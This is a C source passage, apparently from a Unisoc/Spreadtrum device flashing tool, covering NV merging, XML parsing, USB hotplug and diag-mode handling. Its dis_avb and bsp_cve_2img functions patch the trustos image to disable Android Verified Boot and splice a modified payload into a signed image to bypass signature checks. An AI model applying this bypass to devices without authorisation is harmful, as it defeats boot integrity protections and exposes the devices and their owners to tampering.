	size_t bytes_written = fwrite(mem, sizeof(unsigned char), size, file);
	if (bytes_written != size) {
		DBG_LOG("Failed to write the file.\n");
		fclose(file);
		free(mem);
		return 0;
	}
	fclose(file);
	free(mem);
	return size;
}

/* The TOS payload starts right after the 0x200-byte DHTB header, so the
 * in-image virtual address of a byte is (file offset - DHTB_HDR_SIZE). */
#define DHTB_HDR_SIZE 0x200u

static size_t find_bytes(const uint8_t *mem, size_t size, const char *pat) {
	size_t plen = strlen(pat);
	if (size < plen)
		return (size_t)-1;
	for (size_t i = 0; i + plen <= size; i++)
		if (!memcmp(&mem[i], pat, plen))
			return i;
	return (size_t)-1;
}

static int is_func_prologue(uint32_t insn) {
	if ((insn & 0xFFC07FFFu) == 0xA9807BFDu) /* stp x29, x30, [sp, #-imm]! */
		return 1;
	if ((insn & 0xFFC003FFu) == 0xD10003FFu) /* sub sp, sp, #imm */
		return 1;
	return 0;
}

/* Find the instruction that loads the address of the marker string.
 * libavb code uses adrp/add pairs for string literals; the adrp page is
 * computed from the in-image virtual address. */
static size_t find_marker_ref(const uint8_t *mem, size_t size, size_t marker_off) {
	uint64_t target = (uint64_t)marker_off - DHTB_HDR_SIZE;
	uint64_t page[32] = { 0 };
	int valid[32] = { 0 };

	for (size_t i = DHTB_HDR_SIZE; i + 4 <= size; i += 4) {
		uint32_t insn = *(const uint32_t *)&mem[i];
		if ((insn & 0x9F000000u) == 0x90000000u) { /* ADRP */
			int rd = insn & 31;
			int64_t imm = ((int64_t)((insn >> 5) & 0x7FFFF) << 2) | ((insn >> 29) & 3);
			if (imm & (1 << 20))
				imm -= 1 << 21;
			page[rd] = (((uint64_t)i - DHTB_HDR_SIZE) & ~0xFFFULL) + ((uint64_t)imm << 12);
			valid[rd] = 1;
		}
		else if ((insn & 0xFF800000u) == 0x91000000u) { /* ADD (immediate, 64-bit) */
			int rn = (insn >> 5) & 31;
			uint64_t imm12 = (insn >> 10) & 0xFFF;
			if (insn & (1u << 22))
				imm12 <<= 12;
			if (valid[rn] && page[rn] + imm12 == target)
				return i;
		}
	}
	return (size_t)-1;
}

/* Walk back from the xref to the enclosing function entry. */
static size_t find_func_start(const uint8_t *mem, size_t ref) {
	size_t lo = DHTB_HDR_SIZE;
	for (size_t i = ref; i >= DHTB_HDR_SIZE + 4; i -= 4) {
		if (*(const uint32_t *)&mem[i - 4] == 0xD65F03C0u) { /* ret */
			lo = i;
			break;
		}
	}
	for (size_t i = lo; i < ref; i += 4)
		if (is_func_prologue(*(const uint32_t *)&mem[i]))
			return i;
	return lo;
}

/* Next function entry after the current one (a prologue following a ret). */
static size_t find_func_end(const uint8_t *mem, size_t size, size_t start) {
	int seen_ret = 0;
	for (size_t i = start + 4; i + 4 <= size; i += 4) {
		uint32_t insn = *(const uint32_t *)&mem[i];
		if (insn == 0xD65F03C0u)
			seen_ret = 1;
		else if (seen_ret && is_func_prologue(insn))
			return i;
	}
	return size;
}

int dis_avb(const char *filename) {
	uint8_t *mem;
	size_t size = 0;
	mem = loadfile(filename, &size, 0);
	if (!mem)
		ERR_EXIT("loadfile(\"%s\") failed\n", filename);

	sys_img_header *sys_img_hdr = (sys_img_header *)mem;
	sprdsignedimageheader *img_hdr = (sprdsignedimageheader *)&mem[sys_img_hdr->mImgSize + 0x200];;
	if (img_hdr->payload_offset != sizeof(sys_img_header)) {
		DBG_LOG("image already patched\n");
		free(mem);
		return 0;
	}
	//need x32 x64 check here
	size_t start_pos = 0;
	size_t patch_pos = 0;

	/* Locate the "enter avb_slot_verify" wrapper by its log string, then
	 * restrict the mov/epilogue scan to the function that references it. */
	size_t marker = find_bytes(mem, size, "### enter avb_slot_verify. ###");
	if (marker == (size_t)-1)
		marker = find_bytes(mem, size, "enter avb_slot_verify");
	if (marker == (size_t)-1) {
		DBG_LOG("avb marker not found, skip saving!!!\n");
		free(mem);
		return 0;
	}
	size_t ref = find_marker_ref(mem, size, marker);
	if (ref == (size_t)-1) {
		DBG_LOG("avb marker at 0x%zx has no xref (not an AArch64 TOS?), skip saving!!!\n", marker);
		free(mem);
		return 0;
	}
	size_t scan_lo = find_func_start(mem, ref);
	size_t scan_hi = find_func_end(mem, size, scan_lo);
	DBG_LOG("avb marker at 0x%zx, xref at 0x%zx, function 0x%zx-0x%zx\n",
		marker, ref, scan_lo, scan_hi);

	for (size_t i = scan_lo; i + 32 <= scan_hi; i += 4) {
		uint32_t current = *(uint32_t *)&mem[i];
		if (current == 0xD65F03C0 || (current & 0xFF00FFFF) == 0xA8007BFD) {
			start_pos = 0;
		}
		else if ((current & 0xFF00FFFF) == 0xA9007BFD) {
			start_pos = i;
		}
		else if (start_pos) {
			int count1 = 0, count2 = 0, ldp_count = 0, ret_flag = 0;
			for (int m = 0; m < 20; m += 4) {
				if (*(uint8_t *)&mem[i + m + 3] == 0xA9)
					ldp_count++;
				else
					break;
			}
			if (ldp_count == 5) {
				for (int m = 24; m < 32; m += 4) {
					if (*(uint32_t *)&mem[i + m] == 0xD65F03C0)
						ret_flag++;
				}
				if (ret_flag) {
					if (*(uint16_t *)&mem[i - 4] == 0x3E0 && *(uint8_t *)&mem[i - 7] == 0x3) {
						for (size_t m = start_pos; m < i; m += 4) {
							if (*(uint32_t *)&mem[m] >> 16 == 0x9400) {
								count1++;
							}
							else if (*(uint32_t *)&mem[m] >> 16 == 0xb400) {
								count2++;
							}
						}
						if (count1 && count2 && count1 + count2 > 2) {
							DBG_LOG("detected mov at 0x%zx\n", i - 4);
							patch_pos = i - 4;
						}
					}
				}
			}
		}
	}
	if (!patch_pos) {
		DBG_LOG("dis_avb: skip saving!!!\n");
		free(mem);
		return 0;
	}
	DBG_LOG("patch mov at 0x%zx\n", patch_pos);
	*(uint32_t *)&mem[patch_pos] = 0x52800000;
	FILE *file = fopen("tos-noavb", "wb");
	if (file == NULL) {
		DBG_LOG("Failed to create the file.\n");
		free(mem);
		return 0;
	}
	size_t bytes_written = fwrite(mem, sizeof(unsigned char), size, file);
	if (bytes_written != size) {
		DBG_LOG("Failed to write the file.\n");
		fclose(file);
		free(mem);
		return 0;
	}
	fclose(file);
	free(mem);

	return 1;
}

#define MULTI_HEADER 0
//MULTI_HEADER work for 0+0, not work for type 0+1 or 1+1
//unsigned_img_name can be raw_payload
int bsp_cve_2img(const char *signed_img_name, const char *unsigned_img_name, const char *merged_img_name) {
	size_t signed_img_size = 0, modified_img_size = 0;

	uint8_t *signed_img = loadfile(signed_img_name, &signed_img_size, 0),
		*modified_img = loadfile(unsigned_img_name, &modified_img_size, 16),
		*out_put_file = NULL;
	uint8_t *signed_img0 = signed_img, *modified_img0 = modified_img;

	if (!signed_img || !modified_img) ERR_EXIT("load files failed\n");
	modified_img_size = ((modified_img_size + 15) / 16) * 16;

	size_t orig_signed_img_size = (*(uint32_t *)&signed_img[0x30]);

	signed_img_size -= sizeof(sys_img_header);
#if MULTI_HEADER
	size_t modified_img_headers_size = 0;
#endif
	size_t orig_modified_img_size = *(uint32_t *)&modified_img[0x30];
	if (*(uint32_t *)modified_img == 0x42544844 && orig_modified_img_size) {
#if MULTI_HEADER
		modified_img_headers_size = modified_img_size - orig_modified_img_size - sizeof(sys_img_header);
#endif
		modified_img_size = orig_modified_img_size;
		modified_img += sizeof(sys_img_header);
	}

#if MULTI_HEADER
	if (!(out_put_file = (uint8_t *)malloc(sizeof(sys_img_header) + modified_img_size + modified_img_headers_size + signed_img_size))) ERR_EXIT("malloc failed\n");
#else
	if (!(out_put_file = (uint8_t *)malloc(sizeof(sys_img_header) + modified_img_size + signed_img_size))) ERR_EXIT("malloc failed\n");
#endif

	sys_img_header *sys_img_hdr = (sys_img_header *)signed_img;
	sprdsignedimageheader *img_hdr = (sprdsignedimageheader *)&signed_img[sys_img_hdr->mImgSize + 0x200];;
	signed_img += sizeof(sys_img_header);

#if MULTI_HEADER
	memcpy(out_put_file + sizeof(sys_img_header) + modified_img_size, modified_img + modified_img_size, modified_img_headers_size);
	sys_img_hdr->mImgSize += modified_img_size + modified_img_headers_size;
	img_hdr->payload_offset += modified_img_size + modified_img_headers_size;
	img_hdr->cert_offset += modified_img_size + modified_img_headers_size;
#else
	sys_img_hdr->mImgSize += modified_img_size;
	img_hdr->payload_offset += modified_img_size;
	img_hdr->cert_offset += modified_img_size;
#endif

	memcpy(out_put_file, sys_img_hdr, sizeof(sys_img_header));
	memcpy(out_put_file + sizeof(sys_img_header), modified_img, modified_img_size);
#if MULTI_HEADER
	memcpy(out_put_file + sizeof(sys_img_header) + modified_img_size + modified_img_headers_size, signed_img, signed_img_size);
#else
	memcpy(out_put_file + sizeof(sys_img_header) + modified_img_size, signed_img, signed_img_size);
#endif
	free(signed_img0);
	free(modified_img0);

	FILE *fo = fopen(merged_img_name, "wb");
	if (fo == NULL) {
		DBG_LOG("Failed to create the file.\n");
		free(out_put_file);
		return 0;
	}
#if MULTI_HEADER
	fwrite(out_put_file, 1, sizeof(sys_img_header) + modified_img_size + modified_img_headers_size + signed_img_size, fo);
#else
	fwrite(out_put_file, 1, sizeof(sys_img_header) + modified_img_size + signed_img_size, fo);
#endif
	fclose(fo);
	free(out_put_file);
	return 1;
}

void dis_avb_with_cve(spdio_t *io, unsigned step) {
	get_partition_info(io, "sml", 1);
	if (!gPartInfo.size || !dump_partition(io, gPartInfo.name, 0, gPartInfo.size, "sml", step)) {
		DBG_LOG("get sml failed.\n");
		return;
	}

	get_partition_info(io, "trustos", 1);
	if (!gPartInfo.size || !dump_partition(io, gPartInfo.name, 0, gPartInfo.size, "trustos", step)) {
		DBG_LOG("get tos failed.\n");
		return;
	}

	char *fix_fn_tos = get_fix_fn("trustos");
	if (!dis_avb(fix_fn_tos)) {
		DBG_LOG("dis_avb: failed or already patched.\n");
		free(fix_fn_tos);
		return;
	}

	char *fix_fn_sml = get_fix_fn("sml");
	if (!bsp_cve_2img(fix_fn_sml, "tos-noavb", "tos-noavb-bsp-bypassed")) {
		DBG_LOG("bsp_cve: failed or already patched.\n");
		free(fix_fn_tos);
		free(fix_fn_sml);
		return;
	}

	load_partition_unify(io, gPartInfo.name, "tos-noavb-bsp-bypassed", step);
	free(fix_fn_tos);
	free(fix_fn_sml);
}

static void nv_cali_apply(uint16_t type, uint16_t version,
	uint8_t *dst_payload, const uint8_t *old_payload, size_t len,
	uint8_t *nv_out) {
	uint32_t ts;

	if (type == SPD_CALI_GSM_ITEM_ID) {
		if (version == 0xFF0A) {
			spd_cali_gsm_ver_a_to_a(dst_payload, 0, 0, old_payload, 0, 0);
			return;
		}
		if (version == 0xFF0B) {
			spd_cali_gsm_ver_b_to_b(dst_payload, 0, 0, old_payload, 0, 0);
			return;
		}
		memcpy(dst_payload, old_payload, len);
		return;
	}

	if (version == 3) {
		spd_cali_xtd_ver3_to3(dst_payload, 0, 0, old_payload, 0, 0);
		ts = (uint32_t)time(NULL);
		memcpy(nv_out, &ts, sizeof(ts));
		return;
	}
	if (version == 4) {
		spd_cali_xtd_ver4_to4(dst_payload, 0, 0, old_payload, 0, 0);
		ts = (uint32_t)time(NULL);
		memcpy(nv_out, &ts, sizeof(ts));
		return;
	}
	memcpy(dst_payload, old_payload, len);
}

void merge_nv(spdio_t *io, const uint8_t *a, size_t a_size, const uint8_t *b, size_t b_size, uint8_t *c, size_t *c_size) {
	NVEntry *nvid_list_offset = calloc(0x10000, sizeof(NVEntry));
	if (!nvid_list_offset) ERR_EXIT("malloc failed\n");
	size_t pos = 4;
	if (*(uint32_t *)a == 0x4e56) pos += 0x200;
	while (pos + 4 <= a_size) {
		uint16_t type = *(uint16_t *)(a + pos);
		uint16_t length = *(uint16_t *)(a + pos + 2);
		if (length == 0 || pos + 4 + length > a_size) break;
		pos += 4;
		nvid_list_offset[type].length = length;
		nvid_list_offset[type].offset = pos;
		pos += length;

		pos = (pos + 3) & 0xFFFFFFFC;
		if (pos + 2 <= a_size && *(uint16_t *)(a + pos) == 0xffff) break;
	}

	uint8_t *c_ptr = c;
	pos = 4;
	if (*(uint32_t *)b == 0x4e56) pos += 0x200;
	memcpy(c_ptr, b + pos - 4, 4);
	c_ptr += 4;
	*c_size = 4;
	while (pos + 4 <= b_size) {
		uint16_t type = *(uint16_t *)(b + pos);
		uint16_t length = *(uint16_t *)(b + pos + 2);
		if (pos + 4 + length > b_size) break;
		pos += 4;

		uint16_t olen = (nvid_list_offset[type].length + 3) & 0xFFFFFFFC;
		uint16_t nlen = (length + 3) & 0xFFFFFFFC;
		int use_old = io->nvid_list[type] && olen == nlen;

		if (use_old) {
			if (type == SPD_CALI_GSM_ITEM_ID || type == SPD_CALI_TD_ITEM_ID) {
				size_t old_off = nvid_list_offset[type].offset;
				uint16_t old_ver, new_ver;
				size_t expected;

				memcpy(&old_ver, a + old_off, sizeof(old_ver));
				memcpy(&new_ver, b + pos, sizeof(new_ver));
				expected = spd_cali_expected_size(type == SPD_CALI_TD_ITEM_ID, old_ver);
				if (old_ver == new_ver && (expected == 0 || length == expected)) {
					memcpy(c_ptr, b + pos - 4, 4 + length);
					nv_cali_apply(type, old_ver, c_ptr + 4, a + old_off, length, c);
					c_ptr += 4 + length;
					*c_size += 4 + length;
				}
			}
			else {
				*(uint16_t *)c_ptr = type;
				*(uint16_t *)(c_ptr + 2) = nvid_list_offset[type].length;
				memcpy(c_ptr + 4, a + nvid_list_offset[type].offset, nvid_list_offset[type].length);
				c_ptr += 4 + nvid_list_offset[type].length;
				*c_size += 4 + nvid_list_offset[type].length;
			}
		}
		else {
			memcpy(c_ptr, b + pos - 4, 4 + length);
			c_ptr += 4 + length;
			*c_size += 4 + length;
		}
		nvid_list_offset[type].saved = 1;
		pos += length;
		pos = (pos + 3) & 0xFFFFFFFC;
		*c_size = (*c_size + 3) & 0xFFFFFFFC;
		c_ptr = c + *c_size;
		if (pos + 2 <= b_size && *(uint16_t *)(b + pos) == 0xffff) break;
	}
	for (int i = 0; i < 0x10000; i++) {
		if (nvid_list_offset[i].length && nvid_list_offset[i].saved == 0) {
			*(uint16_t *)c_ptr = i;
			*(uint16_t *)(c_ptr + 2) = nvid_list_offset[i].length;
			memcpy(c_ptr + 4, a + nvid_list_offset[i].offset, nvid_list_offset[i].length);
			c_ptr += 4 + nvid_list_offset[i].length;
			*c_size += 4 + nvid_list_offset[i].length;
			*c_size = (*c_size + 3) & 0xFFFFFFFC;
			c_ptr = c + *c_size;

		}
	}
	uint8_t endbuf[] = { 0xff,0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff };
	memcpy(c_ptr, endbuf, 8);
	*c_size += 8;
	free(nvid_list_offset);
}

xmlNode *findFirstNodeByName(xmlNode *node, const xmlChar *targetName) {
	if (node->type == XML_ELEMENT_NODE && xmlStrEqual(node->name, targetName)) {
		return node;
	}
	xmlNode *child = node->children;
	while (child) {
		xmlNode *found = findFirstNodeByName(child, targetName);
		if (found) return found;
		child = child->next;
	}
	return NULL;
}

int get_nvlist_xml(spdio_t *io, char *fn) {
	xmlDoc *doc;
	xmlNode *root;
	doc = xmlReadFile(fn, NULL, 0);
	if (doc == NULL) return 0;
	root = xmlDocGetRootElement(doc);
	io->nvid_list = calloc(0x10000, sizeof(int));
	if (!io->nvid_list) ERR_EXIT("malloc failed\n");
	xmlNode *NVItem_node = findFirstNodeByName(root, (const xmlChar *)"NVItem");
	if (!NVItem_node) {
		DBG_LOG("can't find NVItem from input\n");
		return 0;
	}
	do {
		for (xmlNode *cur = NVItem_node->children; cur != NULL; cur = cur->next) {
			if (xmlStrEqual(cur->name, (const xmlChar *)"ID")) {
				xmlChar *id_str = xmlNodeGetContent(cur);
				if (id_str) {
					long id = strtol((const char *)id_str, NULL, 0);
					if (id < 0x10000) {
						io->nvid_list[id] = 1;
						if (io->verbose) DBG_LOG("saved id 0x%lX to list\n", id);
					}
					xmlFree(id_str);
				}
				break;
			}
		}
		NVItem_node = NVItem_node->next;
	} while (NVItem_node != NULL);
	xmlFreeDoc(doc);
	io->nvid_list[5] = 1;
	io->nvid_list[0x179] = 1;
	io->nvid_list[0x186] = 1;
	io->nvid_list[0x1e4] = 1;
	io->nvid_list[2] = 1;
	io->nvid_list[0x516] = 1;
	io->nvid_list[0x12d] = 1;
	io->nvid_list[0x9c4] = 1;
	return 1;
}

int get_nvlist_cfg(spdio_t *io, char *fn) {
	char line[512];
	unsigned int id = 0;
	FILE *cfg_fd;

	if (!(cfg_fd = fopen(fn, "rb"))) return 0;
	io->nvid_list = calloc(0x10000, sizeof(int));
	if (!io->nvid_list) ERR_EXIT("malloc failed\n");
	while (fgets(line, sizeof(line), cfg_fd)) {
		if (line[0] == '#' || line[0] == '\0') continue;
		if (-1 == sscanf(line, "%*s %x", &id)) continue;
		io->nvid_list[id] = 1;
		if (io->verbose) DBG_LOG("saved id 0x%X to list\n", id);
	}
	fclose(cfg_fd);
	io->nvid_list[5] = 1;
	io->nvid_list[0x179] = 1;
	io->nvid_list[0x186] = 1;
	io->nvid_list[0x1e4] = 1;
	io->nvid_list[2] = 1;
	io->nvid_list[0x516] = 1;
	io->nvid_list[0x12d] = 1;
	io->nvid_list[0x9c4] = 1;
	return 1;
}

#if _WIN32
const _TCHAR CLASS_NAME[] = _T("Sample Window Class");

HWND g_hWnd;

LRESULT CALLBACK WndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam) {
	static BOOL interface_checked = FALSE;
	static BOOL is_diag = FALSE;
	switch (message) {
	case WM_DEVICECHANGE:
		if (DBT_DEVICEARRIVAL == wParam || DBT_DEVICEREMOVECOMPLETE == wParam) {
			PDEV_BROADCAST_HDR pHdr = (PDEV_BROADCAST_HDR)lParam;
			PDEV_BROADCAST_DEVICEINTERFACE pDevInf;
			PDEV_BROADCAST_PORT pDevPort;
			switch (pHdr->dbch_devicetype) {
			case DBT_DEVTYP_DEVICEINTERFACE:
				pDevInf = (PDEV_BROADCAST_DEVICEINTERFACE)pHdr;
#if USE_LIBUSB
				if (DBT_DEVICEREMOVECOMPLETE == wParam) {
					libusb_device **currentports = FindPort(0);
					if (currentports == NULL) m_bOpened = -1;
					else {
						libusb_device **port = currentports;
						while (*port != NULL) {
							if (curPort == *port) break;
							port++;
						}
						if (*port == NULL) m_bOpened = -1;
						libusb_free_device_list(currentports, 1);
						currentports = NULL;
					}
				}
#else
				if (my_strstr(pDevInf->dbcc_name, _T("VID_1782&PID_4D00"))) interface_checked = TRUE;
				else if (my_strstr(pDevInf->dbcc_name, _T("VID_1782&PID_4D03"))) {
					interface_checked = TRUE;
					is_diag = TRUE;
				}
#endif
				break;
#if !USE_LIBUSB
			case DBT_DEVTYP_PORT:
				if (interface_checked) {
					pDevPort = (PDEV_BROADCAST_PORT)pHdr;
					DWORD changedPort = my_strtoul(pDevPort->dbcp_name + 3, NULL, 0);
					if (DBT_DEVICEARRIVAL == wParam) {
						if (!curPort) {
							if (is_diag) {
								DWORD *currentports = FindPort("SPRD DIAG");
								if (currentports) {
									for (DWORD *port = currentports; *port != 0; port++) {
										if (changedPort == *port) {
											curPort = changedPort;
											break;
										}
									}
									free(currentports);
									currentports = NULL;
								}
							}
							else {
								curPort = changedPort;
							}
						}
					}
					else {
						if (curPort == changedPort) m_bOpened = -1; // no need to judge changedPort for DBT_DEVICEREMOVECOMPLETE
					}
					interface_checked = FALSE;
					is_diag = FALSE;
				}
				break;
#endif
			}
		}
	}

	return DefWindowProc(hWnd, message, wParam, lParam);
}

DWORD WINAPI ThrdFunc(LPVOID lpParam) {
	WNDCLASS wc = { 0 };
	wc.lpfnWndProc = WndProc;
	wc.hInstance = GetModuleHandle(NULL);
	wc.lpszClassName = CLASS_NAME;
	if (0 == RegisterClass(&wc)) return -1;

	g_hWnd = CreateWindowEx(0, CLASS_NAME, _T(""), WS_OVERLAPPEDWINDOW,
		CW_USEDEFAULT, CW_USEDEFAULT, CW_USEDEFAULT, CW_USEDEFAULT,
		NULL, // Parent window
		NULL, // Menu
		GetModuleHandle(NULL), // Instance handle
		NULL // Additional application data
	);
	if (g_hWnd == NULL) return -1;

	DEV_BROADCAST_DEVICEINTERFACE NotificationFilter;
#if USE_LIBUSB
	const GUID GUID_DEVINTERFACE = { 0xa5dcbf10, 0x6530, 0x11d2,{ 0x90, 0x1f, 0x00, 0xc0, 0x4f, 0xb9, 0x51, 0xed } };
#else
	const GUID GUID_DEVINTERFACE = { 0x86e0d1e0, 0x8089, 0x11d0,{ 0x9c, 0xe4, 0x08, 0x00, 0x3e, 0x30, 0x1f, 0x73 } };
#endif
	ZeroMemory(&NotificationFilter, sizeof(NotificationFilter));
	NotificationFilter.dbcc_size = sizeof(DEV_BROADCAST_DEVICEINTERFACE);
	NotificationFilter.dbcc_devicetype = DBT_DEVTYP_DEVICEINTERFACE;
	NotificationFilter.dbcc_classguid = GUID_DEVINTERFACE;
	if (RegisterDeviceNotification(g_hWnd, &NotificationFilter, DEVICE_NOTIFY_WINDOW_HANDLE) == NULL) return -1;

	MSG msg;
	while (GetMessage(&msg, NULL, 0, 0)) {
		TranslateMessage(&msg);
		DispatchMessage(&msg);
	}

	return 0;
}
#endif

#if !USE_LIBUSB
void ChangeMode(spdio_t *io, int ms, int bootmode) {
	if (bootmode >= 0x80) ERR_EXIT("mode not exist\n");
	DWORD bytes_written;
	int ret = 0, done = 0;

	while (done != 1) {
		DBG_LOG("Waiting for boot_diag/cali_diag/dl_diag connection (%ds)\n", ms / 1000);
		for (int i = 0; ; i++) {
			if (curPort) {
				if (!call_ConnectChannel(io->handle, curPort, WM_RCV_CHANNEL_DATA, io->m_dwRecvThreadID)) ERR_EXIT("Connection failed\n");
				break;
			}
			if (!(i % 20)) {
				DWORD *ports;
				if ((ports = FindPort("SPRD U2S Diag"))) {
					for (DWORD *port = ports; *port != 0; port++) {
						if (call_ConnectChannel(io->handle, *port, WM_RCV_CHANNEL_DATA, io->m_dwRecvThreadID)) {
							curPort = *port;
							break;
						}
					}
					free(ports);
					ports = NULL;
					if (m_bOpened) break;
				}
			}
			if (100 * i >= ms) ERR_EXIT("find port failed\n");
			usleep(100000);
		}

		uint8_t payload[10] = { 0x7e,0,0,0,0,8,0,0xfe,0x82,0x7e };
		if (!bootmode) {
			uint8_t hello[10] = { 0x7e,0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e };

			if (io->verbose >= 2) {
				DBG_LOG("send (%d):\n", (int)sizeof(hello));
				print_mem(stderr, hello, sizeof(hello));
			}
			if (!(bytes_written = call_Write(io->handle, hello, sizeof(hello)))) ERR_EXIT("Error writing to serial port\n");
			if (!recv_msg(io)) ERR_EXIT("read response from boot mode failed\n");
			ret = recv_type(io);
			if (ret == BSL_REP_VER ||
				ret == BSL_REP_VERIFY_ERROR ||
				ret == BSL_REP_UNSUPPORTED_COMMAND) {
				return;
			}
			bootmode = 2;
			done = -1;
		}
		else payload[8] = bootmode + 0x80;

		if (io->verbose >= 2) {
			DBG_LOG("send (%d):\n", (int)sizeof(payload));
			print_mem(stderr, payload, sizeof(payload));
		}
		if (!(bytes_written = call_Write(io->handle, payload, sizeof(payload)))) ERR_EXIT("Error writing to serial port\n");
		if (recv_msg(io)) {
			ret = recv_type(io);
			if (ret == BSL_REP_VER ||
				ret == BSL_REP_VERIFY_ERROR ||
				ret == BSL_REP_UNSUPPORTED_COMMAND) {
				if (ret == BSL_REP_VER) { if (io->raw_buf[8] < '4') return; }
				else return;
			}
			else if (ret != 0x7e7e) {
				uint8_t autod[] = { 0x7e,0,0,0,0,0x20,0,0x68,0,0x41,0x54,0x2b,0x53,0x50,0x52,0x45,0x46,0x3d,0x22,0x41,0x55,0x54,0x4f,0x44,0x4c,0x4f,0x41,0x44,0x45,0x52,0x22,0xd,0xa,0x7e };
				usleep(500000);
				if (io->verbose >= 2) {
					DBG_LOG("send (%d):\n", (int)sizeof(autod));
					print_mem(stderr, autod, sizeof(autod));
				}
				if ((bytes_written = call_Write(io->handle, autod, sizeof(autod)))) {
					if (recv_msg(io)) done = -1;
				}
			}
		}
		else done = -1;
		for (int i = 0; ; i++) {
			if (m_bOpened == -1) {
				call_DisconnectChannel(io->handle);
				ret = 0;
				curPort = 0;
				m_bOpened = 0;
				if (done == -1) done = 1;
				break;
			}
			if (i >= 100) {
				if (ret != BSL_REP_VER) DBG_LOG("Warning: kick reboot timeout\n");
				return;
			}
			usleep(100000);
		}
	}
}

DWORD WINAPI RcvDataThreadProc(LPVOID lpParam) {
	spdio_t *io = (spdio_t *)lpParam;
	static int plen = 6;

	MSG msg;
	PeekMessage(&msg, NULL, 0, 0, PM_NOREMOVE);

	SetEvent(io->m_hRecvThreadState);

	while (GetMessage(&msg, NULL, 0, 0)) {
		switch (msg.message) {
		case WM_RCV_CHANNEL_DATA:
			if (io->verbose >= 2) {
				DBG_LOG("recv (%d):\n", (int)msg.lParam);
				print_mem(stderr, (uint8_t *)msg.wParam, (int)msg.lParam);
			}
			int is_decoded = 0;
			if (recv_transcode(io, (const uint8_t *)msg.wParam, (int)msg.lParam, &plen, &is_decoded)) {
				if (is_decoded || (plen == io->raw_len && recv_check_crc(io))) {
					plen = 6;
					SetEvent(io->m_hOprEvent);
				}
			}
			call_FreeMem(io->handle, (LPVOID)msg.wParam);
			break;
		default:
			break;
		}
	}

	SetEvent(io->m_hRecvThreadState);

	return 0;
}

BOOL CreateRecvThread(spdio_t *io) {
	io->m_hRecvThreadState = CreateEvent(NULL, TRUE, FALSE, NULL);
	io->m_hOprEvent = CreateEvent(NULL, TRUE, FALSE, NULL);
	io->m_hRecvThread = CreateThread(NULL, 0, RcvDataThreadProc, io, 0, &io->m_dwRecvThreadID);
	if (io->m_hRecvThreadState == NULL || io->m_hOprEvent == NULL || io->m_hRecvThread == NULL) {
		return FALSE;
	}

	DWORD bWaitCode = WaitForSingleObject(io->m_hRecvThreadState, 5000);
	if (bWaitCode != WAIT_OBJECT_0) {
		return FALSE;
	}
	else {
		ResetEvent(io->m_hRecvThreadState);
	}
	return TRUE;
}

void DestroyRecvThread(spdio_t *io) {
	if (io->m_hRecvThread == NULL) {
		return;
	}

	PostThreadMessage(io->m_dwRecvThreadID, WM_QUIT, 0, 0);

	WaitForSingleObject(io->m_hRecvThreadState, INFINITE);
	ResetEvent(io->m_hRecvThreadState);

	if (io->m_hRecvThread) {
		CloseHandle(io->m_hRecvThread);
		io->m_hRecvThread = NULL;
	}

	if (io->m_hRecvThreadState) {
		CloseHandle(io->m_hRecvThreadState);
		io->m_hRecvThreadState = NULL;
	}

	if (io->m_hOprEvent) {
		CloseHandle(io->m_hOprEvent);
		io->m_hOprEvent = NULL;
	}

	io->m_dwRecvThreadID = 0;
}
#else
libusb_hotplug_callback_handle gHotplugCbHandle = 0;

// SPRD DIAG, bInterfaceNumber 0
// SPRD LOG, bInterfaceNumber 1
// Since find_endpoints() ignored bInterfaceNumber 1, 0x4d03 works in HotplugCbFunc()
int HotplugCbFunc(libusb_context *ctx, libusb_device *device, libusb_hotplug_event event, void *user_data) {
	if (event == LIBUSB_HOTPLUG_EVENT_DEVICE_ARRIVED) { if (!curPort) curPort = device; }
	else { if (curPort == device) m_bOpened = -1; }
	return 0;
}

#ifndef _MSC_VER
pthread_t gUsbEventThrd;
void *UsbThrdFunc(void *param) {
	int ret;
	while (bListenLibusb) {
		ret = libusb_handle_events(NULL);
		if (ret < 0)
			DBG_LOG("libusb_handle_events() failed: %s\n", libusb_error_name(ret));
	}
	return NULL;
}

void startUsbEventHandle(void) {
	int ret = libusb_hotplug_register_callback(
		NULL,
		LIBUSB_HOTPLUG_EVENT_DEVICE_ARRIVED | LIBUSB_HOTPLUG_EVENT_DEVICE_LEFT,
		LIBUSB_HOTPLUG_NO_FLAGS,
		0x1782,
		LIBUSB_HOTPLUG_MATCH_ANY,
		LIBUSB_HOTPLUG_MATCH_ANY,
		HotplugCbFunc,
		NULL,
		&gHotplugCbHandle);
	if (ret != LIBUSB_SUCCESS) ERR_EXIT("libusb_hotplug_register_callback failed, error: %d\n", ret);

	bListenLibusb = 1;
	ret = pthread_create(&gUsbEventThrd, NULL, UsbThrdFunc, NULL);
	if (ret != 0) {
		libusb_hotplug_deregister_callback(NULL, gHotplugCbHandle);
		ERR_EXIT("Failed to create thread, error: %d\n", ret);
	}
}

void stopUsbEventHandle(void) {
	bListenLibusb = 0;
	libusb_hotplug_deregister_callback(NULL, gHotplugCbHandle);

	int ret = pthread_join(gUsbEventThrd, NULL);
	if (ret != 0) DBG_LOG("Failed to join thread, error: %d\n", ret);
}
#else
HANDLE gUsbEventThrd;
DWORD WINAPI UsbThrdFunc(LPVOID param) {
	int ret;
	while (bListenLibusb) {
		ret = libusb_handle_events(NULL);
		if (ret < 0)
			DBG_LOG("libusb_handle_events() failed: %s\n", libusb_error_name(ret));
	}
	return 0;
}

void startUsbEventHandle(void) {
	int ret = libusb_hotplug_register_callback(
		NULL,
		LIBUSB_HOTPLUG_EVENT_DEVICE_ARRIVED | LIBUSB_HOTPLUG_EVENT_DEVICE_LEFT,
		LIBUSB_HOTPLUG_NO_FLAGS,
		0x1782,
		LIBUSB_HOTPLUG_MATCH_ANY,
		LIBUSB_HOTPLUG_MATCH_ANY,
		HotplugCbFunc,
		NULL,
		&gHotplugCbHandle);
	if (ret != LIBUSB_SUCCESS) ERR_EXIT("libusb_hotplug_register_callback failed, error: %d\n", ret);

	bListenLibusb = 1;
	gUsbEventThrd = CreateThread(NULL, 0, UsbThrdFunc, NULL, 0, NULL);
	if (!gUsbEventThrd) {
		libusb_hotplug_deregister_callback(NULL, gHotplugCbHandle);
		ERR_EXIT("Failed to create thread, error: %d\n", ret);
	}
}

void stopUsbEventHandle(void) {
	bListenLibusb = 0;
	libusb_hotplug_deregister_callback(NULL, gHotplugCbHandle);

	WaitForSingleObject(gUsbEventThrd, INFINITE);
